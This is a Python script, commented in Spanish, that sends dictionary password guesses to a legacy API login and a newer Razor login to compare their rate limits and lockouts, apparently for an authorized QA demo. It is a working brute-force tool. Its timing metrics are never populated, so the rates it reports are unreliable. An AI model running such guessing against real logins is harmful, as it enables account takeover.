#!/usr/bin/env python3
"""
Comparador de resistencia del ingreso: legacy (API React) vs SGH (Razor Login).

Uso exclusivo en entornos de laboratorio / QA con autorización. No incluye claves reales.
"""
from __future__ import annotations

import argparse
import hashlib
import json
import re
import ssl
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass, field
from datetime import datetime, timezone
from html import unescape
from pathlib import Path
from typing import Any, Iterable


@dataclass
class IntentoResultado:
    objetivo: str
    numero: int
    clave_etiqueta: str
    estado_http: int
    milisegundos: float
    categoria: str
    detalle: str
    instante: float = 0.0  # segundos desde inicio del ataque (monotonic)


@dataclass
class Informe:
    rut: str
    resultados: list[IntentoResultado] = field(default_factory=list)
    intento_acierto: int | None = None
    clave_acertada: str | None = None

    def agregar(self, item: IntentoResultado) -> None:
        self.resultados.append(item)

    def registrar_acierto(self, numero: int, clave: str) -> None:
        self.intento_acierto = numero
        self.clave_acertada = clave


def cargar_config(ruta: Path) -> dict[str, Any]:
    with ruta.open(encoding="utf-8") as fuente:
        return json.load(fuente)


def cargar_claves(ruta: Path, limite: int | None) -> list[str]:
    if not ruta.is_file():
        ejemplo = Path(__file__).with_name("diccionario_con_clave_lab.ejemplo.txt")
        pista = (
            f"No existe {ruta}. Cree el archivo (una clave por línea). "
            f"Ejemplo: Copy-Item {ejemplo.name} claves-lab.txt y agregue la clave QA al final."
        )
        raise SystemExit(pista)
    claves: list[str] = []
    for linea in ruta.read_text(encoding="utf-8").splitlines():
        texto = linea.strip()
        if not texto or texto.startswith("#"):
            continue
        claves.append(texto)
        if limite is not None and len(claves) >= limite:
            break
    if not claves:
        raise SystemExit(f"No hay claves en {ruta}")
    return claves


def contexto_ssl(verificar: bool) -> ssl.SSLContext | None:
    if verificar:
        return None
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx


def http_json(
    url: str,
    cuerpo: dict[str, Any],
    headers: dict[str, str],
    timeout: float,
    ctx: ssl.SSLContext | None,
) -> tuple[int, float, Any, str]:
    datos = json.dumps(cuerpo).encode("utf-8")
    cabeceras = dict(headers)
    if "Content-Type" not in cabeceras:
        cabeceras["Content-Type"] = "application/json"
    solicitud = urllib.request.Request(url, data=datos, headers=cabeceras, method="POST")
    inicio = time.perf_counter()
    try:
        with urllib.request.urlopen(solicitud, timeout=timeout, context=ctx) as respuesta:
            crudo = respuesta.read().decode("utf-8", errors="replace")
            estado = respuesta.getcode()
    except urllib.error.HTTPError as error:
        crudo = error.read().decode("utf-8", errors="replace")
        estado = error.code
    except urllib.error.URLError as error:
        return 0, (time.perf_counter() - inicio) * 1000, None, str(error.reason)
    duracion = (time.perf_counter() - inicio) * 1000
    try:
        parseado = json.loads(crudo) if crudo else None
    except json.JSONDecodeError:
        parseado = None
    return estado, duracion, parseado, crudo[:500]


def http_form(
    url: str,
    campos: dict[str, str],
    cookies: dict[str, str],
    timeout: float,
    ctx: ssl.SSLContext | None,
) -> tuple[int, float, str, dict[str, str]]:
    datos = urllib.parse.urlencode(campos).encode("utf-8")
    cabeceras = {
        "Content-Type": "application/x-www-form-urlencoded",
        "Cookie": "; ".join(f"{k}={v}" for k, v in cookies.items()),
    }
    solicitud = urllib.request.Request(url, data=datos, headers=cabeceras, method="POST")
    inicio = time.perf_counter()
    try:
        with urllib.request.urlopen(solicitud, timeout=timeout, context=ctx) as respuesta:
            html = respuesta.read().decode("utf-8", errors="replace")
            estado = respuesta.getcode()
            nuevas = parsear_cookies(respuesta.headers)
    except urllib.error.HTTPError as error:
        html = error.read().decode("utf-8", errors="replace")
        estado = error.code
        nuevas = parsear_cookies(error.headers)
    except urllib.error.URLError as error:
        return 0, (time.perf_counter() - inicio) * 1000, "", {"_error": str(error.reason)}
    duracion = (time.perf_counter() - inicio) * 1000
    cookies.update(nuevas)
    return estado, duracion, html, cookies


def http_get(
    url: str,
    cookies: dict[str, str],
    timeout: float,
    ctx: ssl.SSLContext | None,
) -> tuple[int, str, dict[str, str]]:
    cabeceras = {
        "User-Agent": "SGH-ComparadorSeguridad/1.0 (laboratorio)",
        "Accept": "text/html,application/xhtml+xml",
    }
    if cookies:
        cabeceras["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())
    solicitud = urllib.request.Request(url, headers=cabeceras, method="GET")
    try:
        with urllib.request.urlopen(solicitud, timeout=timeout, context=ctx) as respuesta:
            html = respuesta.read().decode("utf-8", errors="replace")
            estado = respuesta.getcode()
            nuevas = parsear_cookies(respuesta.headers)
    except urllib.error.HTTPError as error:
        html = error.read().decode("utf-8", errors="replace")
        estado = error.code
        nuevas = parsear_cookies(error.headers)
    except urllib.error.URLError as error:
        return 0, "", {**cookies, "_error": str(error.reason)}
    cookies.update(nuevas)
    return estado, html, cookies


def parsear_cookies(headers: Any) -> dict[str, str]:
    salida: dict[str, str] = {}
    if headers is None:
        return salida
    for cabecera, valor in headers.items():
        if cabecera.lower() != "set-cookie":
            continue
        parte = valor.split(";", 1)[0]
        if "=" not in parte:
            continue
        nombre, contenido = parte.split("=", 1)
        salida[nombre.strip()] = contenido.strip()
    return salida


QA_LEGACY_API_BASE = "https://apisghqa.nwr-it.cl"
QA_LEGACY_SPA_BASE = "https://sghqa.nwr-it.cl"


def legacy_base_url_parece_spa_iis(base_url: str) -> bool:
    """True cuando baseUrl es el front React en IIS (POST /api/* → 405)."""
    bajo = base_url.lower().rstrip("/")
    if bajo == QA_LEGACY_SPA_BASE.lower():
        return True
    return "sghqa.nwr-it.cl" in bajo and "apisghqa" not in bajo


def normalizar_legacy_base_url(base_url: str) -> tuple[str, str | None]:
    """Si baseUrl es el SPA QA conocido, devuelve el host del API .NET."""
    original = (base_url or "").rstrip("/")
    if not original:
        return original, None
    if legacy_base_url_parece_spa_iis(original):
        api = QA_LEGACY_API_BASE.rstrip("/")
        return api, (
            f"AVISO: legacy.baseUrl en config es {original} (SPA IIS). "
            f"Se usará {api} para POST. Corrija config.local.json (o copie config.qa.ejemplo.json)."
        )
    return original, None


def aplicar_correccion_legacy_qa_en_config(config: dict[str, Any]) -> str | None:
    legacy = config.get("legacy")
    if not isinstance(legacy, dict) or legacy.get("noCorregirBaseUrlQa"):
        return None
    nueva, aviso = normalizar_legacy_base_url(str(legacy.get("baseUrl", "")))
    if aviso:
        legacy["baseUrl"] = nueva
    return aviso


def http_get_simple(
    url: str,
    timeout: float,
    ctx: ssl.SSLContext | None,
    *,
    accept: str = "application/json",
) -> tuple[int, str]:
    cabeceras = {
        "User-Agent": "SGH-ComparadorSeguridad/1.0 (laboratorio)",
        "Accept": accept,
    }
    solicitud = urllib.request.Request(url, headers=cabeceras, method="GET")
    try:
        with urllib.request.urlopen(solicitud, timeout=timeout, context=ctx) as respuesta:
            return respuesta.getcode(), respuesta.read().decode("utf-8", errors="replace")
    except urllib.error.HTTPError as error:
        return error.code, error.read().decode("utf-8", errors="replace")
    except urllib.error.URLError as error:
        return 0, str(error.reason)


def validar_legacy_api(cfg: dict[str, Any], timeout: float, ctx: ssl.SSLContext | None) -> tuple[bool, str]:
    base = cfg.get("baseUrl", "").rstrip("/")
    if not base:
        return False, "Falta legacy.baseUrl en el config."
    base, aviso_spa = normalizar_legacy_base_url(base)
    if aviso_spa:
        cfg = {**cfg, "baseUrl": base}
    ruta_probe = "/api/usuarios/mensajeAutorizacion"
    url_get = base + ruta_probe
    estado, cuerpo = http_get_simple(url_get, timeout, ctx)
    if estado == 405 or (cuerpo and "<html" in cuerpo.lower() and "not allowed" in cuerpo.lower()):
        return (
            False,
            f"GET {url_get} devolvió IIS/405 (HTML). Apunte legacy.baseUrl al API .NET "
            f"(QA: {QA_LEGACY_API_BASE}), no al SPA.",
        )
    if parece_spa_legacy_react(cuerpo):
        return (
            False,
            f"GET {url_get} devolvió HTML del SPA. legacy.baseUrl debe ser el host del API "
            f"(QA: {QA_LEGACY_API_BASE}).",
        )
    try:
        parseado = json.loads(cuerpo) if cuerpo else None
    except json.JSONDecodeError:
        parseado = None
    prefijo = f"{aviso_spa} " if aviso_spa else ""
    if estado == 200 and isinstance(parseado, dict) and parseado.get("mensajeTitulo"):
        detalle_get = prefijo + "GET mensajeAutorizacion OK (API legado)."
    elif estado == 200 and parseado is not None:
        detalle_get = prefijo + f"GET {ruta_probe} HTTP 200 JSON."
    else:
        return False, f"GET {url_get} HTTP {estado}: no parece API legado ({recortar(cuerpo, 120)})."

    sondeo = intentar_legacy(cfg, "00000000-0", "probe-comparador", 0, timeout, ctx)
    if sondeo.categoria == "error_config":
        return False, sondeo.detalle
    if sondeo.estado_http in (400, 401, 403) or sondeo.categoria == "rechazado":
        return True, f"{detalle_get} POST preauthenticate HTTP {sondeo.estado_http} (rechazo esperado en sondeo)."
    if sondeo.categoria.startswith("exito"):
        return True, f"{detalle_get} POST preauthenticate respondió éxito en sondeo (revisar RUT de prueba)."
    return True, f"{detalle_get} POST preauthenticate HTTP {sondeo.estado_http} ({sondeo.categoria})."


def validar_sgh_login(cfg: dict[str, Any], timeout: float, ctx: ssl.SSLContext | None) -> tuple[bool, str]:
    base = cfg.get("baseUrl", "").rstrip("/")
    if not base:
        return False, "Falta sgh.baseUrl en el config."
    login = base + cfg.get("loginPath", "/Cuenta/Login")
    estado, html, _cookies = http_get(login, {}, timeout, ctx)
    if legacy_base_url_parece_spa_iis(base) or (
        parece_spa_legacy_react(html) and "__requestverificationtoken" not in html.lower()
    ):
        return (
            False,
            f"GET {login} es SPA legacy, no login Razor SGH. Use NewRest local (ej. https://localhost:7079).",
        )
    token = extraer_token_antifalsificacion(html)
    if token:
        return True, f"GET {login} incluye __RequestVerificationToken (login Razor SGH)."
    if "localhost:7xxx" in login:
        return False, "Reemplace sgh.baseUrl (localhost:7xxx) por el puerto de dotnet run."
    return False, f"GET {login} HTTP {estado}: sin token antifalsificación ({recortar(html, 100)})."


def validar_config_demo(
    config: dict[str, Any],
    *,
    objetivo: str = "ambos",
    timeout: float = 30.0,
) -> dict[str, Any]:
    salida: dict[str, Any] = {"objetivo": objetivo, "legacy": None, "sgh": None, "listo_para_demo": False}
    ok_todo = True
    aviso_correccion = aplicar_correccion_legacy_qa_en_config(config)
    if aviso_correccion:
        salida["aviso_legacy_base_url"] = aviso_correccion
    if objetivo in ("legacy", "ambos"):
        ctx = contexto_ssl(config.get("legacy", {}).get("verificarCertificadoTls", True))
        ok, detalle = validar_legacy_api(dict(config.get("legacy", {})), timeout, ctx)
        salida["legacy"] = {"ok": ok, "detalle": detalle}
        ok_todo = ok_todo and ok
    if objetivo in ("sgh", "ambos"):
        ctx = contexto_ssl(config.get("sgh", {}).get("verificarCertificadoTls", True))
        ok, detalle = validar_sgh_login(config.get("sgh", {}), timeout, ctx)
        salida["sgh"] = {"ok": ok, "detalle": detalle}
        ok_todo = ok_todo and ok
    salida["listo_para_demo"] = ok_todo
    return salida


def parece_spa_legacy_react(html: str) -> bool:
    bajo = html.lower()
    return "webpackjsonphotel-web-app" in bajo or (
        'id="root"' in bajo and "login-form" not in bajo and "__requestverificationtoken" not in bajo
    )


def extraer_token_antifalsificacion(html: str) -> str | None:
    patrones = (
        r'name=["\']__RequestVerificationToken["\'][^>]*value=["\']([^"\']+)["\']',
        r'value=["\']([^"\']+)["\'][^>]*name=["\']__RequestVerificationToken["\']',
        r'name=["\']__RequestVerificationToken["\'][^>]*value=([^ >]+)',
    )
    for patron in patrones:
        coincidencia = re.search(patron, html, flags=re.IGNORECASE)
        if coincidencia:
            return unescape(coincidencia.group(1).strip("\"'"))
    return None


def extraer_avisos_login(html: str) -> list[str]:
    mensajes: list[str] = []
    for bloque in re.finditer(
        r'<li class="aviso aviso-error[^"]*"[^>]*>.*?<span>([^<]+)</span>',
        html,
        flags=re.DOTALL | re.IGNORECASE,
    ):
        mensajes.append(unescape(re.sub(r"\s+", " ", bloque.group(1)).strip()))
    for bloque in re.finditer(r'class="login-field-error"[^>]*>([^<]+)<', html, flags=re.IGNORECASE):
        mensajes.append(unescape(bloque.group(1).strip()))
    return mensajes


def tiene_espera_ingreso(html: str) -> bool:
    return "data-espera-segundos" in html or "Demasiados intentos" in html


def _json_indica_paso_perfil_legacy(valor: Any) -> bool:
    if valor is None:
        return False
    if isinstance(valor, dict):
        for clave, contenido in valor.items():
            clave_b = str(clave).lower()
            if clave_b in ("perfiles", "profiles", "campamentos", "asignaciones", "asignacionperfil"):
                if isinstance(contenido, list) and len(contenido) > 0:
                    return True
            if clave_b in ("success", "exito", "ok") and contenido is True:
                return True
            if _json_indica_paso_perfil_legacy(contenido):
                return True
    if isinstance(valor, list):
        return any(_json_indica_paso_perfil_legacy(item) for item in valor)
    return False


def clasificar_legacy(estado: int, cuerpo: Any, crudo: str) -> tuple[str, str]:
    if estado == 0:
        return "error_red", crudo or "sin respuesta"
    texto = json.dumps(cuerpo, ensure_ascii=False) if cuerpo is not None else crudo
    bajo = texto.lower()
    if estado == 405 or (crudo and "not allowed" in crudo.lower() and "<html" in crudo.lower()):
        return (
            "error_config",
            "El servidor no acepta POST en preauthenticate (IIS/405). "
            f"legacy.baseUrl debe ser el API .NET (QA: {QA_LEGACY_API_BASE}), no {QA_LEGACY_SPA_BASE}.",
        )
    if estado in (200, 201) and cuerpo is not None:
        if isinstance(cuerpo, dict):
            if cuerpo.get("success") is True or cuerpo.get("exito") is True:
                return "exito_preauthenticate", "preauthenticate aceptó credenciales"
            token = cuerpo.get("token") or cuerpo.get("jwt")
            if token:
                return "exito", "token emitido"
            if _json_indica_paso_perfil_legacy(cuerpo):
                return "exito_preauthenticate", "perfiles/campamentos devueltos"
        return "rechazado", recortar(texto, 200)
    if "bloque" in bajo or "block" in bajo or "intentos" in bajo:
        return "bloqueo_cuenta", recortar(texto, 200)
    if estado == 429:
        return "limite_velocidad", recortar(texto, 200)
    return "rechazado", recortar(texto, 200)


def clasificar_sgh(estado: int, html: str, cookies: dict[str, str]) -> tuple[str, str]:
    if "_error" in cookies:
        return "error_red", cookies["_error"]
    avisos = extraer_avisos_login(html)
    texto = " | ".join(avisos) if avisos else ""
    if tiene_espera_ingreso(html):
        return "limite_velocidad_ip", texto or "cookie o UI de espera activa"
    if any(c.startswith("sgh.espera") for c in cookies.keys()):
        return "limite_velocidad_ip", texto or "cookie sgh.espera"
    bajo = texto.lower()
    if "bloqueada" in bajo and "30 minutos" in bajo:
        return "bloqueo_cuenta", texto
    if "quedan" in bajo or "queda 1 intento" in bajo:
        return "intento_fallido_contado", texto
    if "credenciales inválidas" in bajo or "clave incorrecta" in bajo:
        return "intento_fallido", texto
    if "perfil" in html.lower() and 'name="AsignacionPerfilId"' in html:
        return "exito_preauthenticate", "formulario en paso perfil (clave válida)"
    if estado in (301, 302):
        return "redireccion", "posible ingreso (revisar manualmente)"
    return "indefinido", texto or recortar(html, 120)


def recortar(texto: str, maximo: int) -> str:
    limpio = re.sub(r"\s+", " ", texto).strip()
    return limpio if len(limpio) <= maximo else limpio[: maximo - 1] + "…"


def intentar_legacy(
    cfg: dict[str, Any],
    rut: str,
    clave: str,
    numero: int,
    timeout: float,
    ctx: ssl.SSLContext | None,
) -> IntentoResultado:
    base, _ = normalizar_legacy_base_url(cfg.get("baseUrl", ""))
    ruta = cfg.get("preauthenticatePath", "/api/usuarios/preauthenticate")
    url = base + ruta
    campos = cfg.get("campos", {"rut": "rut", "clave": "password"})
    valor_clave = clave
    if cfg.get("enviarHashMd5") or cfg.get("hashearClaveMd5"):
        valor_clave = hashlib.md5(clave.encode("utf-8")).hexdigest().lower()
    cuerpo = {
        campos["rut"]: rut,
        campos["clave"]: valor_clave,
    }
    headers = cfg.get("headers", {})
    estado, ms, parseado, crudo = http_json(url, cuerpo, headers, timeout, ctx)
    categoria, detalle = clasificar_legacy(estado, parseado, crudo)
    return IntentoResultado("legacy", numero, enmascarar_clave(clave), estado, ms, categoria, detalle)


def intentar_sgh(
    cfg: dict[str, Any],
    rut: str,
    clave: str,
    numero: int,
    timeout: float,
    ctx: ssl.SSLContext | None,
    cookies: dict[str, str],
) -> IntentoResultado:
    base = cfg["baseUrl"].rstrip("/")
    login = base + cfg.get("loginPath", "/Cuenta/Login")
    estado_get, html, cookies = http_get(login, cookies, timeout, ctx)
    if cookies.get("_error"):
        return IntentoResultado(
            "sgh",
            numero,
            enmascarar_clave(clave),
            0,
            0,
            "error_red",
            f"No se pudo abrir {login}: {cookies['_error']}",
        )
    token = extraer_token_antifalsificacion(html)
    if not token:
        detalle = f"No se encontró __RequestVerificationToken en {login}."
        if parece_spa_legacy_react(html):
            detalle = (
                f"GET {login} devuelve el SPA React legacy (IIS), no el login Razor de SGH. "
                f"En config.local.json use sgh.baseUrl del sitio NewRest_PORT (ej. https://localhost:7079), "
                f"no el mismo host que legacy (sghqa)."
            )
        elif estado_get and estado_get != 200:
            detalle += f" HTTP GET={estado_get}."
        elif "localhost:7xxx" in login:
            detalle += " Reemplace localhost:7xxx en config.local.json."
        return IntentoResultado(
            "sgh",
            numero,
            enmascarar_clave(clave),
            estado_get,
            0,
            "error_config",
            detalle,
        )
    campos = {
        "__RequestVerificationToken": token,
        "Rut": rut,
        "Contrasena": clave,
        "Paso": "credenciales",
    }
    estado, ms, html_post, cookies = http_form(login, campos, cookies, timeout, ctx)
    categoria, detalle = clasificar_sgh(estado, html_post, cookies)
    return IntentoResultado("sgh", numero, enmascarar_clave(clave), estado, ms, categoria, detalle)


def enmascarar_clave(clave: str) -> str:
    if len(clave) <= 2:
        return "***"
    return clave[0] + "*" * (len(clave) - 2) + clave[-1]


def es_defensa_activa(categoria: str) -> bool:
    return "bloqueo" in categoria or "limite" in categoria


def es_exito_hasta_perfil(categoria: str) -> bool:
    return categoria in ("exito_preauthenticate", "exito") or categoria.startswith("exito")


def metricas_por_objetivo(filas: list[IntentoResultado]) -> dict[str, Any]:
    if not filas:
        return {}
    inicio = min(r.instante for r in filas)
    fin = max(r.instante for r in filas)
    duracion = max(fin - inicio, 0.001)
    primer_defensa = next((r for r in filas if es_defensa_activa(r.categoria)), None)
    rechazados_sin_defensa = sum(
        1 for r in filas if r.categoria.startswith("intento_fallido") or r.categoria == "rechazado"
    )
    return {
        "intentos": len(filas),
        "duracion_segundos": round(duracion, 2),
        "intentos_por_segundo": round(len(filas) / duracion, 2),
        "primer_bloqueo_cuenta": next((r.numero for r in filas if "bloqueo" in r.categoria), None),
        "primer_limite_velocidad": next((r.numero for r in filas if "limite" in r.categoria), None),
        "segundos_hasta_primera_defensa": round(primer_defensa.instante - inicio, 2) if primer_defensa else None,
        "intentos_antes_defensa": (primer_defensa.numero - 1) if primer_defensa else len(filas),
        "defensa_observada": primer_defensa is not None,
        "rechazos_sin_barrera": rechazados_sin_defensa,
        "categorias": {},
    }


def resumir(informe: Informe, incluir_clave_plana: bool = False) -> dict[str, Any]:
    resumen: dict[str, Any] = {"rut": informe.rut, "por_objetivo": {}}
    for objetivo in ("legacy", "sgh"):
        filas = [r for r in informe.resultados if r.objetivo == objetivo]
        if not filas:
            continue
        datos = metricas_por_objetivo(filas)
        for fila in filas:
            datos["categorias"][fila.categoria] = datos["categorias"].get(fila.categoria, 0) + 1
        resumen["por_objetivo"][objetivo] = datos
    legacy = resumen["por_objetivo"].get("legacy")
    sgh = resumen["por_objetivo"].get("sgh")
    if informe.intento_acierto is not None and informe.clave_acertada is not None:
        entrada = {
            "intento": informe.intento_acierto,
            "llego_a_seleccion_perfil": True,
        }
        entrada["clave"] = (
            informe.clave_acertada if incluir_clave_plana else enmascarar_clave(informe.clave_acertada)
        )
        resumen["clave_encontrada_en_diccionario"] = entrada
    else:
        resumen["clave_encontrada_en_diccionario"] = None
    if legacy and sgh:
        resumen["veredicto_demo"] = {
            "sgh_activo_defensa": sgh.get("defensa_observada", False),
            "legacy_activo_defensa": legacy.get("defensa_observada", False),
            "mensaje": (
                "SGH frenó el ataque (límite por IP y/o bloqueo de cuenta); legacy siguió aceptando intentos."
                if sgh.get("defensa_observada") and not legacy.get("defensa_observada")
                else "Revisar métricas: se esperaba defensa en SGH y ausencia en legacy."
            ),
        }
    return resumen


def escribir_informe_markdown(informe: Informe, ruta: Path) -> None:
    resumen = resumir(informe)
    lineas = [
        "# Comparación de ingreso (laboratorio)",
        "",
        f"Generado: {datetime.now(timezone.utc).isoformat()}",
        f"RUT probado: `{informe.rut}`",
        "",
        "## Resumen",
        "",
        "```json",
        json.dumps(resumen, indent=2, ensure_ascii=False),
        "```",
        "",
        "## Detalle por intento",
        "",
        "| Objetivo | # | Clave (enmascarada) | HTTP | ms | Categoría | Detalle |",
        "|---|---:|---|---:|---:|---|---|",
    ]
    for r in informe.resultados:
        detalle = r.detalle.replace("|", "\\|")
        lineas.append(
            f"| {r.objetivo} | {r.numero} | {r.clave_etiqueta} | {r.estado_http} | {r.milisegundos:.0f} | {r.categoria} | {detalle} |"
        )
    veredicto = resumen.get("veredicto_demo")
    if veredicto:
        lineas.extend(
            [
                "",
                "## Veredicto (demo)",
                "",
                f"- SGH activó defensa: **{veredicto.get('sgh_activo_defensa')}**",
                f"- Legacy activó defensa: **{veredicto.get('legacy_activo_defensa')}**",
                f"- {veredicto.get('mensaje')}",
            ]
        )
    lineas.extend(
        [
            "",
            "## Lectura para la demo",
            "",
            "- **Legacy:** suele aceptar ráfagas de `preauthenticate` sin límite por IP ni aviso de intentos restantes (RN-01 MD5 en servidor).",
            "- **SGH:** límite por IP (8 fallos / 10 min, `RegistroVentanaIngreso`) y bloqueo de cuenta (5 fallos / 30 min, `ReglasCuenta`).",
            "- Usá solo usuarios de prueba y restablecé bloqueos con `he_sp_usuario_reiniciar_intentos` si aplica.",
            "",
        ]
    )
    ruta.write_text("\n".join(lineas), encoding="utf-8")


def parsear_args(argv: Iterable[str] | None = None) -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Inyecta claves de prueba contra legacy y SGH para comparar defensas.")
    parser.add_argument("--config", type=Path, default=Path(__file__).with_name("config.ejemplo.json"))
    parser.add_argument("--rut", required=True, help="RUT de usuario de laboratorio (no producción).")
    parser.add_argument("--claves", type=Path, required=True, help="Archivo de claves inventadas, una por línea.")
    parser.add_argument("--objetivo", choices=("legacy", "sgh", "ambos"), default="ambos")
    parser.add_argument("--max", type=int, default=None, help="Máximo de claves a probar.")
    parser.add_argument("--pausa-ms", type=int, default=None, help="Pausa entre intentos (sobreescribe config).")
    parser.add_argument("--informe", type=Path, default=None, help="Ruta .md de salida.")
    return parser.parse_args(list(argv) if argv is not None else None)


def main(argv: Iterable[str] | None = None) -> int:
    args = parsear_args(argv)
    config = cargar_config(args.config)
    claves = cargar_claves(args.claves, args.max)
    demo = config.get("demo", {})
    pausa_ms = args.pausa_ms if args.pausa_ms is not None else demo.get("pausaMsEntreIntentos", 0)
    timeout = float(demo.get("timeoutSegundos", 30))

    informe = Informe(rut=args.rut)
    cookies_sgh: dict[str, str] = {}
    ctx_legacy = contexto_ssl(config.get("legacy", {}).get("verificarCertificadoTls", True))
    ctx_sgh = contexto_ssl(config.get("sgh", {}).get("verificarCertificadoTls", True))

    for indice, clave in enumerate(claves, start=1):
        if args.objetivo in ("legacy", "ambos"):
            informe.agregar(
                intentar_legacy(config["legacy"], args.rut, clave, indice, timeout, ctx_legacy)
            )
        if args.objetivo in ("sgh", "ambos"):
            informe.agregar(
                intentar_sgh(config["sgh"], args.rut, clave, indice, timeout, ctx_sgh, cookies_sgh)
            )
        if pausa_ms > 0 and indice < len(claves):
            time.sleep(pausa_ms / 1000.0)

    resumen = resumir(informe)
    print(json.dumps(resumen, indent=2, ensure_ascii=False))
    if args.informe:
        escribir_informe_markdown(informe, args.informe)
        print(f"Informe: {args.informe}", file=sys.stderr)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())